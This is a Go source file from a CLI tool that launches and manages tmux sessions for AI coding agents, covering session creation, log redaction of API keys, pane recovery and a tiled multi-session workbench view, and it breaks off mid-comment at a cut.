/*
 * Copyright (c) 2026. AXIOM STUDIO AI Inc.
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package vibeflowcli

import (
	"bytes"
	"fmt"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"text/template"
	"unicode"
)

const sessionPrefix = "vibeflow_"
const deadPaneRecoveryHint = "Press Enter to resume | Ctrl+Q: menu"
const recoverablePaneCondition = "#{&&:#{pane_dead},#{!=:#{@vibeflow_resume},}}"

// Older tmux builds can miss SIGCHLD during libutempter cleanup: the pane is
// dead but its native exit banner never renders. Keep recovery discoverable
// from the same pane state that enables Enter, without waiting for exit status.
// Upstream: https://github.com/tmux/tmux/issues/4559.
const paneRecoveryStatus = "#{?" + recoverablePaneCondition + ",#[bold]Press Enter to resume#[nobold] | ,}"

// TmuxManager handles tmux session lifecycle.
type TmuxManager struct {
	socketName         string
	supportsPopup      bool // true if tmux >= 3.2 (display-popup support)
	safeMousePaneFocus bool // true if tmux >= 3.4 (exiting-pane focus crash fixed)
	logger             *Logger
}

// SetLogger attaches a logger to the TmuxManager for debug output.
func (tm *TmuxManager) SetLogger(l *Logger) {
	tm.logger = l
}

// NewTmuxManager creates a manager with an optional custom socket.
func NewTmuxManager(socketName string) *TmuxManager {
	if socketName == "" {
		socketName = "vibeflow"
	}
	tm := &TmuxManager{socketName: socketName}
	major, minor, ok := detectTmuxVersion()
	tm.supportsPopup = ok && (major > 3 || (major == 3 && minor >= 2))
	tm.safeMousePaneFocus = ok && (major > 3 || (major == 3 && minor >= 4))
	return tm
}

// detectTmuxVersion returns the installed tmux major and minor version.
func detectTmuxVersion() (int, int, bool) {
	out, err := exec.Command("tmux", "-V").CombinedOutput()
	if err != nil {
		return 0, 0, false
	}
	return parseTmuxVersion(string(out))
}

// parseTmuxVersion parses output such as "tmux 3.4" or "tmux next-3.5".
func parseTmuxVersion(output string) (int, int, bool) {
	// Output format: "tmux 3.4" or "tmux next-3.5"
	version := strings.TrimSpace(output)
	version = strings.TrimPrefix(version, "tmux ")
	version = strings.TrimPrefix(version, "next-")
	parts := strings.SplitN(version, ".", 2)
	if len(parts) < 2 {
		return 0, 0, false
	}
	major, err1 := strconv.Atoi(parts[0])
	// Minor may contain suffixes like "2a", so just parse the leading digits.
	minorStr := parts[1]
	minor := 0
	for i, c := range minorStr {
		if c < '0' || c > '9' {
			minorStr = minorStr[:i]
			break
		}
	}
	minor, err2 := strconv.Atoi(minorStr)
	if err1 != nil || err2 != nil {
		return 0, 0, false
	}
	return major, minor, true
}

// TmuxSession represents a running tmux session.
type TmuxSession struct {
	Name      string
	ID        string
	Windows   int
	Attached  bool
	PaneDead  bool
	CreatedAt string
}

// SessionOpts holds parameters for creating a provider-aware tmux session.
type SessionOpts struct {
	PaneID   string            // Respawn this exited pane instead of creating a session.
	Name     string            // Short session name (without prefix).
	Provider string            // Provider key (e.g. "claude", "codex").
	WorkDir  string            // Working directory for the session.
	Command  string            // Resolved launch command.
	Env      map[string]string // Provider-specific environment variables.
	Branch   string            // Git branch for status bar display.
	Project  string            // Project name for status bar display.
	Persona  string            // Persona key for vibeflow sessions.
	// WorktreePath is set when the session runs in an isolated git worktree.
	// Only its presence is used (as a status-bar marker), never its value.
	WorktreePath string
}

// StatusBarOpts holds display parameters for the tmux status bar.
type StatusBarOpts struct {
	Provider string
	Branch   string
	Project  string
	Persona  string // Empty for vanilla (non-vibeflow) sessions.
	// WorktreePath is non-empty when the session runs in a git worktree.
	WorktreePath string
}

// LaunchTemplateVars are the variables available in a Provider's LaunchTemplate.
type LaunchTemplateVars struct {
	WorkDir         string
	Project         string
	Branch          string
	ServerURL       string
	SessionID       string
	SkipPermissions bool
	Model           string
	Binary          string // Resolved binary path (absolute or bare name).
}

// RenderLaunchCommand renders a provider's LaunchTemplate with the given vars.
// If the template is empty, the provider's binary name is returned as-is.
func RenderLaunchCommand(tmpl string, vars LaunchTemplateVars) (string, error) {
	if tmpl == "" {
		return "", nil
	}
	t, err := template.New("launch").Funcs(template.FuncMap{
		"shellQuote": shellQuote,
	}).Parse(tmpl)
	if err != nil {
		return "", fmt.Errorf("parse launch template: %w", err)
	}
	var buf bytes.Buffer
	if err := t.Execute(&buf, vars); err != nil {
		return "", fmt.Errorf("render launch template: %w", err)
	}
	return buf.String(), nil
}

// EnsureServer starts the tmux server on the configured socket if it is not
// already running. This allows the TUI and headless commands to list/create
// sessions without hitting "no server running" errors on the first call.
func (tm *TmuxManager) EnsureServer() error {
	_, err := tm.run("start-server")
	if err != nil {
		return err
	}
	// Configure server-level settings that aren't loaded from the user's
	// tmux.conf (since we use a custom socket). These enable clipboard
	// and terminal passthrough so Cmd+V paste works on macOS.
	for _, opt := range []struct{ key, val string }{
		{"set-clipboard", "on"},
		{"allow-passthrough", "on"},
	} {
		_, _ = tm.run("set", "-s", opt.key, opt.val)
	}
	// Enable mouse support so users can select and copy text with the
	// mouse. Without this, mouse selection is not available in tmux
	// sessions. Users can hold Shift (Linux) or Option (macOS) to
	// bypass tmux and use native terminal selection.
	_, _ = tm.run("set", "-g", "mouse", "on")
	// Keep dead panes alive so the user can see why the agent command
	// exited. Without this, sessions whose command exits immediately
	// are destroyed and disappear from the session list.
	_, _ = tm.run("set", "-g", "remain-on-exit", "on")
	return nil
}

// tmuxListDelim separates the fields ListSessions requests from tmux via the
// list-sessions -F format string. It MUST be a printable delimiter, never a
// control character: tmux sanitizes control characters (including TAB, 0x09)
// to '_' in list-sessions -F output whenever $TMUX is empty/unset — i.e. when
// vibeflow runs from a plain shell instead of inside a tmux client. A TAB
// delimiter therefore collapsed every row into a single field outside tmux, so
// ListSessions returned nothing and the CLI reported "No active sessions" (and
// the first-run wizard gate misfired) even with live sessions (issues #3490 /
// #3486).
//
// ":::" is collision-proof for the split-critical session_name field because
// tmux disallows ':' in session names, and no other emitted field — session_id
// ("$N"), the integer counts, or the created-time string's single ':' — ever
// contains three consecutive colons.
const tmuxListDelim = ":::"

// listSessionsFormat is the -F template for ListSessions, its fields joined by
// tmuxListDelim so the delimiter has a single source of truth shared by the
// request and the parser (parseTmuxSessionLines) — the two cannot drift apart.
var listSessionsFormat = strings.Join([]string{
	"#{session_name}",
	"#{session_id}",
	"#{session_windows}",
	"#{session_attached}",
	"#{session_created_string}",
	"#{pane_dead}",
}, tmuxListDelim)

// ListSessions returns all vibeflow-prefixed tmux sessions.
func (tm *TmuxManager) ListSessions() ([]TmuxSession, error) {
	out, err := tm.run("list-sessions", "-F", listSessionsFormat)
	if err != nil {
		// tmux writes error messages to combined output; err.Error() is just "exit status 1".
		combined := out + " " + err.Error()
		if strings.Contains(combined, "no server running") || strings.Contains(combined, "no sessions") {
			return nil, nil
		}
		return nil, fmt.Errorf("list sessions: %w", err)
	}
	return parseTmuxSessionLines(out), nil
}

// parseTmuxSessionLines parses the tmuxListDelim-delimited output of
// list-sessions -F into TmuxSession values, keeping only vibeflow-prefixed
// sessions. It is a standalone function so the split-critical parsing is unit
// testable without a running tmux server.
func parseTmuxSessionLines(out string) []TmuxSession {
	var sessions []TmuxSession
	for _, line := range strings.Split(strings.TrimSpace(out), "\n") {
		if line == "" {
			continue
		}
		parts := strings.SplitN(line, tmuxListDelim, 6)
		if len(parts) < 5 {
			continue
		}
		name := parts[0]
		if !strings.HasPrefix(name, sessionPrefix) {
			continue
		}
		paneDead := len(parts) >= 6 && parts[5] == "1"
		sessions = append(sessions, TmuxSession{
			Name:      name,
			ID:        parts[1],
			Windows:   atoi(parts[2]),
			Attached:  parts[3] == "1",
			PaneDead:  paneDead,
			CreatedAt: parts[4],
		})
	}
	return sessions
}

// CreateSession creates a new tmux session running the given command.
// For provider-aware sessions, use CreateSessionWithOpts instead.
func (tm *TmuxManager) CreateSession(name, workDir, command string) error {
	return tm.CreateSessionWithOpts(SessionOpts{
		Name:    name,
		WorkDir: workDir,
		Command: command,
	})
}

// secretEnvPrefixes are env assignment prefixes ("KEY=" or a key-name prefix
// for dynamically-named keys) whose values must never reach the log file.
var secretEnvPrefixes = []string{
	"GEMINI_API_KEY=",
	"MCP_TOKEN=",
	"VIBEFLOW_TOKEN=",
	"GATEWAY_API_KEY=",
	"OPENAI_API_KEY=",
	"QWEN_CUSTOM_API_KEY",       // dynamic suffix encodes the endpoint; value is the key
	"OPENAI_COMPAT_API_KEY_",    // endpoint per-vendor key; suffix encodes the vendor
	"OPENAI_COMPAT_API_KEY=",    // endpoint key when no vendor is set
	"COPILOT_PROVIDER_API_KEY=", // copilot endpoint key
	"COPILOT_PROVIDER_BEARER_TOKEN=",
	"ANTHROPIC_CUSTOM_HEADERS=", // gateway mode embeds the API token as "x-axiom-api-key: <token>"
	"ANTHROPIC_AUTH_TOKEN=",
	"ANTHROPIC_API_KEY=",
}

// openaiAPIKeyFlagRe matches `--openai-api-key <value>` (or `=<value>`) inside
// an assembled launch command, where <value> is either a sh-single-quoted
// token (including the `'\”` embedded-quote idiom) or a bare word.
var openaiAPIKeyFlagRe = regexp.MustCompile(`--openai-api-key[= ]('[^']*'(?:\\''[^']*')*|\S+)`)

// redactCommandSecrets masks API-key values embedded in a launch command
// string before it is logged (issue #1993: keys leaked at INFO level via the
// raw command). Commands without key flags are returned unchanged. Our own
// builders no longer emit `--openai-api-key`, but custom launch templates may.
func redactCommandSecrets(command string) string {
	command = openaiAPIKeyFlagRe.ReplaceAllString(command, "--openai-api-key <redacted>")
	// Defence in depth: mask user:password@ in any URL in the command.
	return urlCredentialsRe.ReplaceAllString(command, "://<redacted>@")
}

// urlCredentialsRe matches the "user:password@" part of a URL inside a
// logged command string.
var urlCredentialsRe = regexp.MustCompile(`://[^\s/@'"]+:[^\s/@'"]+@`)

// isSecretEnvKey reports whether the named env var carries a secret whose
// value must never be displayed or logged. Shares secretEnvPrefixes with
// spawn-arg redaction: "KEY="-style entries match the exact name, bare
// entries (dynamically-named keys) match as a name prefix.
func isSecretEnvKey(key string) bool {
	for _, p := range secretEnvPrefixes {
		if strings.HasPrefix(key+"=", p) {
			return true
		}
	}
	return false
}

// envAssignKeyRE matches a POSIX environment variable name — the "KEY" half of a
// "KEY=value" tmux -e assignment. The command-string arg and flags carry spaces,
// dashes, or quotes before their first '=', so they do NOT match and fall through
// to redactCommandSecrets rather than being treated as env assignments.
var envAssignKeyRE = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*$`)

// redactSpawnArg redacts a single tmux spawn argument for logging. Deny-by-default:
// the value of ANY env assignment ("KEY=value" with KEY a valid env var name) is
// masked, so a provider token injected under a user-defined name — e.g. a Codex
// bearer_token_env_var, which no static allowlist can anticipate — can never leak
// to the debug log (issue #2714). The key name is preserved so support can still
// see which vars were set. Non-env args pass through redactCommandSecrets so any
// embedded key flags in the command argument are still masked.
func redactSpawnArg(a string) string {
	if key, _, ok := strings.Cut(a, "="); ok && envAssignKeyRE.MatchString(key) {
		return key + "=<redacted>"
	}
	return redactCommandSecrets(a)
}

// claudeHardeningEnv are Claude Code environment variables vibeflow sets on
// every launched `claude` session so autonomous / tmux-captured sessions stay
// quiet and stable: no mid-session auto-update, no telemetry / error reporting,
// no feedback survey, no non-essential model calls, and no alternate-screen
// buffer (which would break tmux capture and scrollback). Requested by the user
// (issue #3493). These are Claude-Code-specific and are applied only to the
// claude provider.
var claudeHardeningEnv = map[string]string{
	"DISABLE_AUTOUPDATER":                  "1", // no update checks/restarts mid-session
	"DISABLE_UPDATES":                      "1", // blocks all update paths incl. manual
	"DISABLE_TELEMETRY":                    "1", // Statsig opt-out
	"DISABLE_ERROR_REPORTING":              "1", // Sentry opt-out
	"CLAUDE_CODE_DISABLE_FEEDBACK_SURVEY":  "1", // no "How is Claude doing?" prompt
	"DISABLE_NON_ESSENTIAL_MODEL_CALLS":    "1", // skip non-critical API calls
	"CLAUDE_CODE_DISABLE_ALTERNATE_SCREEN": "1", // keep output in main scrollback
}

// withClaudeHardeningEnv returns the environment to apply to a session. For the
// claude provider it overlays claudeHardeningEnv as DEFAULTS onto env — a value
// already present in env for the same key is preserved, so explicit
// user / wizard / config values win. For every other provider env is returned
// unchanged. The input map is never mutated.
func withClaudeHardeningEnv(provider string, env map[string]string) map[string]string {
	if provider != "claude" {
		return env
	}
	merged := make(map[string]string, len(env)+len(claudeHardeningEnv))
	for k, v := range claudeHardeningEnv {
		merged[k] = v
	}
	for k, v := range env { // explicit caller values override the hardening defaults
		merged[k] = v
	}
	return merged
}

// CreateSessionWithOpts creates a tmux session with provider-specific
// options including environment variables and provider-prefixed naming.
func (tm *TmuxManager) CreateSessionWithOpts(opts SessionOpts) error {
	fullName := tm.FullSessionName(opts.Provider, opts.Name)

	// If a tmux session with the same name already exists, refuse to
	// overwrite it. Sessions must coexist — deletion is user-initiated only.
	if opts.PaneID == "" && tm.HasSession(fullName) {
		return fmt.Errorf("session %q already exists — use 'vibeflow delete' to remove it first", fullName)
	}

	// Copilot CLI shows blocking first-run dialogs (folder trust + one-time
	// desktop-app nudge) that would stall an unattended launch; pre-seed its
	// config so they never appear (verified v1.0.79). Non-fatal: worst case
	// the user answers the dialog in the pane. This is the single choke
	// point every launch path (TUI, headless, restart) goes through.
	if opts.Provider == "copilot" {
		if _, err := EnsureCopilotFirstRunConfig(opts.WorkDir); err != nil && tm.logger != nil {
			tm.logger.Warn("copilot first-run pre-seed failed: %v", err)
		}
	}

	args := []string{"new-session", "-d", "-s", fullName, "-c", opts.WorkDir}
	if opts.PaneID != "" {
		// No -k: a second recovery keypress must never kill an already resumed agent.
		args = []string{"respawn-pane", "-t", opts.PaneID, "-c", opts.WorkDir}
	}

	// Set environment variables via tmux -e flags (sent over stdin by
	// runPrivate below, never argv). For the claude provider this
	// also injects the claude hardening defaults (issue #3493).
	for k, v := range withClaudeHardeningEnv(opts.Provider, opts.Env) {
		// Expand ${VAR} references in values against the current environment.
		expanded := os.Expand(v, os.Getenv)
		args = append(args, "-e", fmt.Sprintf("%s=%s", k, expanded))
	}

	if opts.Command != "" {
		args = append(args, opts.Command)
	}

	// Log the full spawn command for debugging.
	if tm.logger != nil {
		// Build the full command line as it would appear in a shell.
		fullArgs := append([]string{"tmux", "-L", tm.socketName}, args...)
		// Redact secrets (env var values and in-command key flags) before logging.
		var redacted []string
		for _, a := range fullArgs {
			redacted = append(redacted, redactSpawnArg(a))
		}
		tm.logger.Debug("spawn %s: %s", opts.Provider, strings.Join(redacted, " "))
		tm.logger.Info("spawn session %q provider=%s workdir=%s command=%q", fullName, opts.Provider, opts.WorkDir, redactCommandSecrets(opts.Command))
	}

	// The env values include secrets (MCP_TOKEN), so keep them off argv.
	_, err := tm.runPrivate(args...)
	if err != nil {
		return fmt.Errorf("create session %q: %w", fullName, err)
	}
	if opts.PaneID != "" {
		return tm.configurePaneRecovery(opts.PaneID, fullName)
	}

	// Keep dead panes visible so the user can see why the agent exited.
	// Set per-session as well as globally in EnsureServer because the
	// global setting is lost when the server restarts (no prior sessions).
	_, _ = tm.run("set-option", "-t", fullName, "remain-on-exit", "on")
	if err := tm.configurePaneRecovery(fullName, fullName); err != nil {
		return err
	}

	// Configure vibeflow-themed status bar for this session.
	_ = tm.ConfigureStatusBar(fullName, StatusBarOpts{
		Provider:     opts.Provider,
		Branch:       opts.Branch,
		Project:      opts.Project,
		Persona:      opts.Persona,
		WorktreePath: opts.WorktreePath,
	})

	return nil
}

// FullSessionName returns the tmux session name with prefix and optional
// provider. Format: "vibeflow_{provider}-{name}" or "vibeflow_{name}".
func (tm *TmuxManager) FullSessionName(provider, name string) string {
	if provider != "" {
		return sessionPrefix + provider + "-" + name
	}
	return sessionPrefix + name
}

// insidePane reports whether this process's terminal is a pane of tm's tmux
// server, so switch-client has a client to move. $TMUX alone does not say so:
// anything launched from a pane inherits it, e.g. VS Code started from an
// agent pane runs the TUI in its own terminal, where switch-client fails with
// "no current client" (#5837). This is tmux's own nested-session test.
func (tm *TmuxManager) insidePane() bool {
	if os.Getenv("TMUX") == "" {
		return false
	}
	stdin, err := os.Stdin.Stat()
	return err == nil && tm.isPaneTTY(stdin)
}

// isPaneTTY reports whether tty is the terminal of a pane on tm's server.
// O(panes): one list-panes call plus a stat per pane.
func (tm *TmuxManager) isPaneTTY(tty os.FileInfo) bool {
	out, err := tm.run("list-panes", "-a", "-F", "#{pane_tty}")
	if err != nil {
		return false
	}
	for path := range strings.FieldsSeq(out) {
		if fi, err := os.Stat(path); err == nil && os.SameFile(tty, fi) {
			return true
		}
	}
	return false
}

// AttachSession attaches to an existing tmux session.
// name can be either a short name (prefix is added) or a full tmux name
// (already prefixed with "vibeflow_").
func (tm *TmuxManager) AttachSession(name string) error {
	return tm.AttachSessionCmd(name).Run()
}

// AttachSessionCmd returns an *exec.Cmd that will attach to the named tmux
// session. The command has Stdin/Stdout/Stderr wired to os.Std*, ready for
// use with tea.ExecProcess.
// When running in one of this server's panes, it uses switch-client instead
// of attach-session.
func (tm *TmuxManager) AttachSessionCmd(name string) *exec.Cmd {
	fullName := tm.ensurePrefix(name)
	var cmd *exec.Cmd
	if tm.insidePane() {
		cmd = exec.Command("tmux", "-L", tm.socketName, "switch-client", "-t", fullName)
	} else {
		cmd = exec.Command("tmux", "-L", tm.socketName, "attach-session", "-t", fullName)
	}
	cmd.Stdin = os.Stdin
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	return cmd
}

// KillSession kills a tmux session.
// name can be either a short name (prefix is added) or a full tmux name.
func (tm *TmuxManager) KillSession(name string) error {
	fullName := tm.ensurePrefix(name)
	_, err := tm.run("kill-session", "-t", fullName)
	return err
}

// FindSessionBySessionID searches running vibeflow tmux sessions for one
// whose name contains sessionID. Returns the full tmux session name or "".
func (tm *TmuxManager) FindSessionBySessionID(sessionID string) string {
	sessions, err := tm.ListSessions()
	if err != nil {
		return ""
	}
	for _, s := range sessions {
		if strings.Contains(s.Name, sessionID) {
			return s.Name
		}
	}
	return ""
}

// HasSession checks if a session with exactly this name exists.
// name can be either a short name (prefix is added) or a full tmux name.
func (tm *TmuxManager) HasSession(name string) bool {
	target := tm.ensurePrefix(name)
	if !strings.HasPrefix(target, "%") {
		// "=" makes tmux match the exact name; a bare target also matches by
		// prefix (vibeflow_claude-feat would resolve to vibeflow_claude-feat-2).
		target = "=" + target
	}
	_, err := tm.run("has-session", "-t", target)
	return err == nil
}

// ensurePrefix returns name with the session prefix, adding it only if
// not already present.
func (tm *TmuxManager) ensurePrefix(name string) string {
	if strings.HasPrefix(name, sessionPrefix) || strings.HasPrefix(name, "%") {
		return name
	}
	return sessionPrefix + name
}

// ResumeConversationID uses persisted exact identity or a dead pane's final
// provider exit hint. Live pane output may still contain earlier conversations.
func (tm *TmuxManager) ResumeConversationID(meta SessionMeta) string {
	var pane string
	if tm != nil && meta.TmuxSession != "" {
		pane, _ = tm.agentPaneID(meta.TmuxSession)
	}
	if pane == "" {
		if supportsExactResume(meta.Provider, meta.ProviderConversationID) && ParseSessionProvider(meta.TmuxSession) == meta.Provider {
			return meta.ProviderConversationID
		}
		return ""
	}
	dead, err := tm.run("display-message", "-p", "-t", pane, "#{pane_dead}")
	if err != nil || strings.TrimSpace(dead) != "1" {
		return ""
	}
	// -J rejoins terminal-wrapped hints, including Codex's long resume line.
	output, err := tm.run("capture-pane", "-p", "-J", "-t", pane, "-S", "-30")
	if err != nil {
		return ""
	}
	return conversationIDFromExitHint(meta.Provider, output)
}

// CapturePaneOutput returns the last N lines of output from a tmux session's
// agent pane, whichever pane of its window has focus. name can be a short
// name, a full tmux session name (prefix is added if needed) or a pane ID.
func (tm *TmuxManager) CapturePaneOutput(name string, lines int) (string, error) {
	fullName := tm.ensurePrefix(name)
	target := fullName
	if pane, err := tm.agentPaneID(fullName); err == nil {
		target = pane
	}
	startLine := fmt.Sprintf("-%d", lines)
	out, err := tm.run("capture-pane", "-p", "-t", target, "-S", startLine)
	if err != nil {
		return "", fmt.Errorf("capture-pane %q: %w", fullName, err)
	}
	return strings.TrimRight(out, "\n"), nil
}

// SendKeys sends keystrokes to a tmux session's active pane, as if the user
// typed them. An "Enter" key is appended automatically. This is the foundational
// primitive for programmatic input injection (e.g. error recovery prompts).
// name can be a short name or full tmux session name (prefix is added if needed).
func (tm *TmuxManager) SendKeys(name, keys string) error {
	if keys == "" {
		return nil
	}
	fullName := tm.ensurePrefix(name)
	if !tm.HasSession(fullName) {
		return fmt.Errorf("send-keys: session %q does not exist", fullName)
	}
	_, err := tm.run("send-keys", "-t", fullName, keys, "Enter")
	if err != nil {
		return fmt.Errorf("send-keys %q: %w", fullName, err)
	}
	return nil
}

// --- Native multi-session workbench (tmux pane-join composition) ---

// workbenchHolderName is the throwaway session that hosts the composed panes
// while the user is in the workbench. It is created on compose and destroyed on
// restore. The name carries the vibeflow prefix but has no provider dash, so it
// never collides with an agent session ("vibeflow_<provider>-<name>").
const workbenchHolderName = sessionPrefix + "workbench"

// isWorkbenchHolder reports whether a full tmux session name is the internal
// workbench composition holder rather than a user agent session. The holder is
// excluded from the TUI session list (#3300): otherwise it appears as
// "workbench" and, while a workbench is composed or orphaned, hides the agent
// sessions whose panes are joined into it.
func isWorkbenchHolder(fullName string) bool {
	return fullName == workbenchHolderName
}

// workbenchStatusKeys are the per-session status-bar options ConfigureStatusBar
// sets. They are captured before a session's pane is joined into the workbench
// and re-applied when the pane is restored, so the vibeflow-themed status bar
// survives the round trip (a recreated session would otherwise fall back to the
// default tmux status bar).
var workbenchStatusKeys = []string{
	"status", "status-style", "status-left", "status-right",
	"status-left-length", "status-right-length", "status-interval",
}

// workbenchSource records a session whose active pane was moved into the
// workbench holder, plus the state needed to return it to a session with the
// same name.
type workbenchSource struct {
	name   string            // original full tmux session name
	paneID string            // pane id, stable across join/break (e.g. "%4")
	status map[string]string // captured status-bar options to re-apply
	kept   bool              // the session outlived the join (Vera's history pane stayed)
	// history is the command of Vera's review history list beside the pane,
	// shown in the workbench as a copy (historyCopy) so the original stays.
	history, historyDir, historyCopy string
}

// WorkbenchComposition is a live pane-join workbench. Restore returns every
// joined pane to its own session (by name) and tears down the holder.
type WorkbenchComposition struct {
	tm           *TmuxManager
	holder       string
	sources      []workbenchSource
	trackOrigins bool // VS Code can still identify panes while their source sessions are consumed.
}

// HolderName returns the tmux session to attach to for the composed view.
func (c *WorkbenchComposition) HolderName() string { return c.holder }

// joinPaneArgs builds the tmux command that moves the src pane (or a session's
// active pane) into the dst window: join-pane -s src -t dst.
func joinPaneArgs(src, dst string) []string {
	return []string{"join-pane", "-s", src, "-t", dst}
}

// tiledLayoutArgs builds the tmux command that arranges the holder's panes in a
// tiled grid.
func tiledLayoutArgs(holder string) []string {
	return []string{"select-layout", "-t", holder, "tiled"}
}

// paneID returns the id of a session's active pane. The id is stable for the
// life of the pane, so it survives being joined into (and broken back out of)
// the workbench holder.
func (tm *TmuxManager) paneID(fullName string) (string, error) {
	out, err := tm.run("display-message", "-t", fullName, "-p", "#{pane_id}")
	if err != nil {
		return "", fmt.Errorf("pane id for %q: %w", fullName, err)
	}
	id := strings.TrimSpace(out)
	if id == "" {
		return "", fmt.Errorf("pane id for %q: empty", fullName)
	}
	return id, nil
}

// isPaneID reports whether s is exactly a tmux pane id such as "%12". Restore
// kills the pane it names, so anything else read back from tmux is not used.
func isPaneID(s string) bool {
	if len(s) < 2 || s[0] != '%' {
		return false
	}
	for _, c := range s[1:] {
		if c < '0' || c > '9' {
			return false
		}
	}
	return true
}

// statusSectionMark separates the per-key output of captureSessionStatus's
// batched show-options sequence. An unset option prints nothing, so each key's
// section needs its own marker for the values to stay aligned with the keys.
const statusSectionMark = "@@vibeflow-status-section@@"

// captureSessionStatus reads the per-session status-bar options so they can be
// re-applied after the session is recreated during Restore. All keys are read
// in one tmux command sequence: one tmux process per key made opening a
// workbench of many sessions measurably slower.
func (tm *TmuxManager) captureSessionStatus(fullName string) map[string]string {
	args := make([]string, 0, len(workbenchStatusKeys)*11)
	for i, k := range workbenchStatusKeys {
		if i > 0 {
			args = append(args, ";")
		}
		args = append(args, "display-message", "-p", statusSectionMark, ";", "show-options", "-t", fullName, "-v", k)
	}
	out, err := tm.run(args...)
	sections := strings.Split(out, statusSectionMark+"\n")
	if err != nil || len(sections) != len(workbenchStatusKeys)+1 || sections[0] != "" {
		// A failed or unexpected batch: read each key on its own.
		return tm.captureSessionStatusEach(fullName)
	}
	vals := make(map[string]string, len(workbenchStatusKeys))
	for i, k := range workbenchStatusKeys {
		if v := strings.TrimRight(sections[i+1], "\n"); v != "" {
			vals[k] = v
		}
	}
	return vals
}

// captureSessionStatusEach reads the status-bar options one tmux call per key.
func (tm *TmuxManager) captureSessionStatusEach(fullName string) map[string]string {
	vals := make(map[string]string, len(workbenchStatusKeys))
	for _, k := range workbenchStatusKeys {
		out, err := tm.run("show-options", "-t", fullName, "-v", k)
		if err != nil {
			continue
		}
		if v := strings.TrimRight(out, "\n"); v != "" {
			vals[k] = v
		}
	}
	return vals
}

// applySessionStatus re-applies captured status-bar options to a session, in
// one tmux command sequence. tmux stops a sequence at its first failing
// command, so a failed batch is retried one option at a time, keeping each
// option independent of the others.
func (tm *TmuxManager) applySessionStatus(fullName string, vals map[string]string) {
	var args []string
	for _, k := range workbenchStatusKeys {
		if v, ok := vals[k]; ok {
			if len(args) > 0 {
				args = append(args, ";")
			}
			args = append(args, "set-option", "-t", fullName, k, v)
		}
	}
	if len(args) == 0 {
		return
	}
	if _, err := tm.run(args...); err == nil {
		return
	}
	for _, k := range workbenchStatusKeys {
		if v, ok := vals[k]; ok {
			_, _ = tm.run("set-option", "-t", fullName, k, v)
		}
	}
}

// ComposeWorkbench joins the active pane of each named session into a single
// throwaway holder window arranged in a tiled grid, giving one natively
// interactive multi-pane view. Attach to the returned composition's HolderName
// for true interactivity, then call Restore to return every pane to its own
// session. At least two sessions are required (fewer has nothing to compose).
// join-pane MOVES a pane — the source session is consumed — so on any failure
// the panes already moved are restored before the error is returned, leaving no
// session stranded in the holder.
func (tm *TmuxManager) ComposeWorkbench(names []string, titles map[string]string) (*WorkbenchComposition, error) {
	full := make([]string, 0, len(names))
	for _, n := range names {
		full = append(full, tm.ensurePrefix(n))
	}
	if len(full) < 2 {
		return nil, fmt.Errorf("workbench needs at least 2 sessions, got %d", len(full))
	}

	holder := workbenchHolderName
	if err := tm.clearStaleHolder(holder); err != nil {
		return nil, err
	}
	if err := tm.createWorkbenchHolder(holder); err != nil {
		return nil, err
	}
	placeholder, err := tm.paneID(holder)
	if err != nil {
		_, _ = tm.run("kill-session", "-t", holder)
		return nil, err
	}

	comp := &WorkbenchComposition{tm: tm, holder: holder}
	if err := tm.composeInto(holder, full, titles, comp); err != nil {
		comp.Restore()
		return nil, err
	}

	// Drop the holder's original shell pane so only agent panes remain, then
	// tile them into a grid and add the bordered chrome + shortcut hint.
	_, _ = tm.run("kill-pane", "-t", placeholder)
	_, _ = tm.run(tiledLayoutArgs(holder)...)
	comp.showWorkbenchHistories()
	tm.configureWorkbenchChrome(holder, workbenchHintSingle)
	return comp, nil
}

// Keyboard-shortcut hints shown in the workbench status bar. Both advertise
// "Ctrl-t: switch session" — Ctrl-t cycles between session panes (bound by
// bindWorkbenchNavKeys). A plain control key is emitted by every terminal,
// unlike Ctrl+arrow which many terminals don't send (#3293); earlier "Ctrl-b o"
// was unreliable and Ctrl-o is used by coding agents. The multi-project hint
// additionally advertises Ctrl-b n/p for cycling projects.
const (
	workbenchHintSingle = "  Ctrl-t: switch session   |   Ctrl-q or Ctrl-b d: back to menu  "
	workbenchHintMulti  = "  Ctrl-t: switch session   |   Ctrl-b n / Ctrl-b p: next / prev project   |   Ctrl-q or Ctrl-b d: back to menu  "
)

// WorkbenchProject is a named group of sessions (one project / working
// directory) composed into a single workbench window by ComposeProjectWorkbench.
type WorkbenchProject struct {
	Label    string   // short project label for the window name / border
	Sessions []string // tmux session names in this project
}

// sanitizeWorkbenchTitle strips terminal-escape / control characters from a
// workbench pane header before it is handed to tmux (#3286, defense-in-depth).
// Persona/Project/Branch can originate from server session JSON, so a crafted
// value could embed escape sequences; tmux filters control chars in border
// titles today, but this closes the gap for any future path that renders them
// raw. Keeps only printable runes (drops C0/C1 controls, ESC, OSC intro, DEL —
// unicode.IsPrint covers all of these) and clamps the length. Space and the "·"
// separator are printable and preserved.
func sanitizeWorkbenchTitle(s string) string {
	const maxRunes = 80
	var b strings.Builder
	n := 0
	for _, r := range s {
		if n >= maxRunes {
			break
		}
		if !unicode.IsPrint(r) {
			continue
		}
		b.WriteRune(r)
		n++
	}
	return b.String()
}

// workbenchPaneTitle is the short label shown on a pane's border in the
// workbench — the session name without the vibeflow_ prefix. Used as the
// fallback header when no persona/project/branch metadata is available.
func workbenchPaneTitle(fullName string) string {
	return sanitizeWorkbenchTitle(strings.TrimPrefix(fullName, sessionPrefix))
}

// workbenchHeader builds the per-pane border label shown in the workbench:
// "persona · project · branch", omitting any component that is empty so a
// session missing (say) a persona still renders a clean "project · branch"
// label. Returns "" when all three are empty, letting the caller fall back to
// workbenchPaneTitle. Each (server-influenced) component is sanitized of
// terminal-escape/control characters before joining (#3286).
func workbenchHeader(persona, project, branch string) string {
	parts := make([]string, 0, 3)
	for _, p := range []string{persona, project, branch} {
		if s := sanitizeWorkbenchTitle(strings.TrimSpace(p)); s != "" {
			parts = append(parts, s)
		}
	}
	return strings.Join(parts, " · ")
}

// composeInto joins the active pane of each session into the target window (a
